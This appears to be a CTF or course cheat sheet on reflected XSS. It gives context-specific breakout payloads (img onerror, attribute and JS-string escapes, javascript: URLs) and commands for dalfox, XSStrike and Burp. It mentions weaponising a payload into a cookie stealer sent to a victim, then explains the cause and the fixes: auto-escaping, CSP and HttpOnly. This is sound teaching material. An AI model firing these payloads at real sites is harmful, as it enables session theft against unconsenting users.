# Reflected XSS

**Signs**: search/query/error message echoes your input; hint "repeats what you type to everyone
who looks".

## 1. Find the context
Send a unique marker with special chars and look at the raw HTML:
```bash
curl -s "$T/?q=zz'\"<>zz" | grep -n 'zz'
```
| Context | Example | Breakout |
|---|---|---|
| HTML body | `<h2>Results for zz</h2>` | `<img src=x onerror=alert(1)>` |
| Attribute (quoted) | `value="zz"` | `"><img src=x onerror=alert(1)>` or `" autofocus onfocus=alert(1) x="` |
| Attribute (unquoted) | `value=zz` | ` onmouseover=alert(1) ` |
| JS string | `var q = 'zz';` | `';alert(1);//` or `</script><script>alert(1)</script>` |
| URL attribute | `href="zz"` | `javascript:alert(1)` |
| Inside `<textarea>`/`<title>` | — | `</textarea><img src=x onerror=alert(1)>` |
Characters escaped? See which survive → [payloads](payloads.md#filter-bypasses).

## 2. Weaponise
Course pattern: page defines a helper (`grant()`) that sets a cookie and goes to `/flag`:
```
$T/?q=<img src=x onerror=grant()>
```
Open the URL **in a browser** (curl doesn't run JS). URL-encode for sharing:
`python -c "import urllib.parse;print(urllib.parse.quote('<img src=x onerror=grant()>'))"`.
Real-world: send the link to the victim → [cookie-theft](cookie-theft.md).

Script check (reflection + context finder): `python scripts/xss/xss_reflect.py "$T/?q=FUZZ"`

Standard tools (find the context, the surviving chars and a working payload):
```bash
dalfox url "$T/?q=test"                                  # prints [V] verified payloads + PoC URL
dalfox url "$T/search" -d "q=test" -C "session=..."      # POST body, with a cookie
python3 XSStrike/xsstrike.py -u "$T/?q=test"             # context analysis + payload ranking
```
**Burp**: Repeater with the marker above to see the context, Intruder on `q` with a payload list
to see which ones come back unescaped. A tool's `alert(1)` proof still needs to become the
course payload (`grant()`) or a cookie stealer.

Seen in: `xss1` (recipe search, `q` reflected raw in header and `value` attribute).

## Why it happens
A request parameter is written into the HTML response **without encoding for its context**, so the
browser parses it as markup/script. Each context needs different encoding (HTML text, attribute,
JS string, URL), and a filter that strips `<script>` misses event handlers (`onerror=`).
```python
return f"<h2>Results for {q}</h2><input value=\"{q}\">"      # q = "<svg onload=alert(1)>"
```

## Fix
- Use the template engine's **auto-escaping** (Jinja2 `{{ q }}`), context-aware encoding for
  attributes/JS/URLs; never `|safe`/`innerHTML` with user data.
- Content-Security-Policy without `unsafe-inline`; `HttpOnly` cookies to limit the damage.

**Explain it (exam)**: "Reflected XSS (CWE-79): the search term is echoed unencoded into the heading and
the `value` attribute, so `"><svg onload=…>` runs script in the victim's browser. Fix: context-aware
output encoding (auto-escaping) + CSP."
